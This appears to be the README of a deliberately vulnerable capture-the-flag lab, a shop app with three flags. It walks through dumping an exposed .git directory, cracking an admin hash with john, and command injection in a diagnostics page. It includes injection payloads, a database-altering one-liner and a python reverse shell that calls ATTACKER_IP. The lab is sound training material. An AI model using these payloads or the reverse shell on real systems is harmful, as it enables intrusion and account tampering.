# Sally's Shop Advanced

A deliberately vulnerable training room built as a **chain** of steps, not a single
bug. It has **three flags**, one for each stage of the chain; the room is completed
when all three are found. The last one needs your own account upgraded from Free to
**Premium**.

| Key       | Title on the room page | Where it is                                                 |
|-----------|------------------------|-------------------------------------------------------------|
| `history` | Old history            | a commit message in the exposed `.git` history              |
| `server`  | Behind the counter     | `flag.txt` next to the app's code, read through diagnostics |
| `premium` | Members only           | the premium page, once `evilTwin` is premium                |

This image is a lab target, not production code. Every weakness is intentional.

## The story

You are the member `evilTwin` (password `kali1234`). The shop works like a real
one: browse the shelf, add candles and soaps to the cart and check out with the
$40 of store credit on your account. Premium is a flag on your account in the
database, and only the shop's server can change it. You reach the server through
the staff tooling, which is admin-only.

The admin account is premium too (the leaked seed says so), but the monthly drop
token goes to member accounts only, so signing in as admin is not enough on its
own: the shell and database steps are still needed.

## The chain

1. **Recon - exposed `.git`.** The web root serves its `.git` directory. Dump it
   (`git-dumper`) and read the history. A commit message holds a deploy token
   (**flag `history`**), and a committed `db/seed.sql` (later "removed") contains
   the `admin` bcrypt hash.
2. **Crack the hash.** The admin password is a weak word. Crack the bcrypt hash
   offline with `john` and `rockyou.txt`, then sign in as
   `admin`.
3. **Command injection -> RCE.** The admin-only page `/admin/diagnostics` pastes
   the host you type straight into a shell command that runs in the app's folder, so
   `example.com; <command>` runs any command as the `shop` user. `x; ls` shows
   `flag.txt` and `x; cat flag.txt` prints it (**flag `server`**). This is full code
   execution, not just a file read.
4. **Database -> Premium.** Read `config.py` for the database path (`/tmp/shop.db`),
   then set `is_premium` on your account and read **flag `premium`** from `/premium`.
   Because step 3 is full RCE, the shortest path is a single injected one-liner that
   opens the database and runs the `UPDATE` (see below). A reverse shell (catch it
   with `nc -lvnp 4444`) is the natural way to *explore* - roam the filesystem, read
   `config.py` interactively - but it is one option, not a required step: every flag
   here can be taken straight from the diagnostics box.

## The vulnerabilities, in the code

- `app.py`, `git_leak()` - serves `/.git/...` as static files (source disclosure).
  The repository itself is generated at startup by `leaked_git.py`, because one of
  its commit messages holds this lab's `history` flag.
- `app.py`, `diagnostics()` - `subprocess.run("nslookup " + target, shell=True)`
  concatenates user input into a shell command (command injection).
- The login (`login()`) is **not** injectable: it uses a parameterised query and
  bcrypt. Breaking in is meant to happen through recon, not SQLi.
- Everything else is closed on purpose so the chain cannot be skipped: templates
  (`templates.py`) are autoescaped, redirects only follow local paths, and the
  session secret is random per container unless `SECRET_KEY` is set.

## Intended solution

```bash
# 1. dump the exposed git repo: the token in a commit message is flag "history",
#    and the deleted seed file still holds the admin hash
git-dumper http://TARGET:8350/.git dump
cd dump && git log
git show <first commit>:db/seed.sql

# 2. crack the bcrypt hash (rockyou)
john --wordlist=rockyou.txt hash.txt      # -> admin : sunshine

# 3. sign in as admin, then on /admin/diagnostics submit a host of:
#    x; ls                -> flag.txt is next to the code
#    x; cat flag.txt      -> flag "server"
#    x; cat config.py     -> the database path (/tmp/shop.db)

# 4. the injection is full RCE, so flip your account to premium with a single
#    injected command, then reload /premium for flag "premium":
#    x; python3 -c "import sqlite3;c=sqlite3.connect('/tmp/shop.db');c.execute(\"UPDATE users SET is_premium=1 WHERE username='evilTwin'\");c.commit()"
#
# Optional - a reverse shell, to roam the box interactively instead of one-liners.
# Catch it with `nc -lvnp 4444`:
#    example.com; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])' &
#    (the trailing & detaches the shell so the request returns)
```

## Flags

The platform generates three flags per lab and passes them as environment variables,
`PWNLABS_FLAG_HISTORY`, `PWNLABS_FLAG_SERVER` and `PWNLABS_FLAG_PREMIUM` (the keys come
from `room.json`). The app reads them into memory and removes them from the
environment, so a shell cannot read them with `env`. At startup it:

- writes the `history` flag into a commit message of the generated repository
  (`/tmp/leaked-git`, served at `/.git`);
- writes the `server` flag to `/tmp/flag.txt`, which the image links as
  `/app/flag.txt`;
- keeps the `premium` flag in memory and shows it only on `/premium`, to a premium
  member.

## Runtime notes

The platform runs every room with a read-only root filesystem, all Linux
capabilities dropped, no new privileges, memory and PID limits, and an isolated
network. To fit:

- the SQLite database, the leaked `.git` repository and `flag.txt` are created at
  startup in `/tmp` (the only writable path);
- the app runs as a non-root user and listens on port `8350`;
- the diagnostic uses `nslookup` (not `ping`, which needs `NET_RAW`, a dropped
  capability);
- the reverse shell uses `python3` (present in the image; alpine has no `bash` and
  a stripped `nc`). It needs the container to be able to reach your listener - fine
  for a local demo, but a hosted deployment needs the attacker on the lab network.

## Walkthrough (spoilers)

### Old history

**What you see.** You are the member `evilTwin` (password `kali1234`). The shop is a chain of weaknesses with three flags. The web root serves its own `.git` directory.

**What it tells you.** Developers think a deleted file is gone, but git remembers. A served `.git` can be dumped, and its history holds a committed secret and the admin's password hash.

**What to do (Kali).** `git-dumper http://<lab>:8350/.git dump`, then `cd dump && git log`. A commit message holds a deploy token — the `history` flag. `git show <first commit>:db/seed.sql` shows the admin bcrypt hash. Crack it offline (`john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`) — it is `sunshine` — and sign in as `admin`.

### Behind the counter

**What you see.** The admin-only page `/admin/diagnostics` runs a host lookup on the host you type.

**What it tells you.** It pastes your input straight into a shell command (`nslookup ...`), so `x; <command>` runs any command as the `shop` user — full code execution, not just a file read.

**What to do.** On `/admin/diagnostics` submit `x; ls` (shows `flag.txt` next to the code), then `x; cat flag.txt` for the `server` flag, and `x; cat config.py` for the database path (`/tmp/shop.db`).

### Members only

**What you see.** The monthly drop is for premium members, and only the server can set the premium flag on an account.

**What it tells you.** Since step 3 is full RCE, flip your own account to premium with one injected command, then read `/premium`.

**What to do.** In the diagnostics box:

```
x; python3 -c "import sqlite3;c=sqlite3.connect('/tmp/shop.db');c.execute(\"UPDATE users SET is_premium=1 WHERE username='evilTwin'\");c.commit()"
```

`x; sqlite3 /tmp/shop.db "UPDATE users SET is_premium=1 WHERE username='evilTwin'"` does the same.

Reload `/premium` for the `premium` flag. (A reverse shell caught with `nc -lvnp 4444` lets you roam the box, but every flag can be taken straight from the diagnostics box.)

## Build

```powershell
python tools/build.py sally-shop-advanced
```

The orchestrator does not pull images, so the image must be built on the Docker
host before a lab can start.

## Run it on its own (without the platform)

```powershell
docker run --rm --read-only --tmpfs /tmp -e PWNLABS_FLAG_HISTORY="pwnlabs{history}" -e PWNLABS_FLAG_SERVER="pwnlabs{server}" -e PWNLABS_FLAG_PREMIUM="pwnlabs{premium}" -p 8350:8350 pwnlabs/sally-shop-advanced:latest
```

Then open http://localhost:8350 and work the chain above.
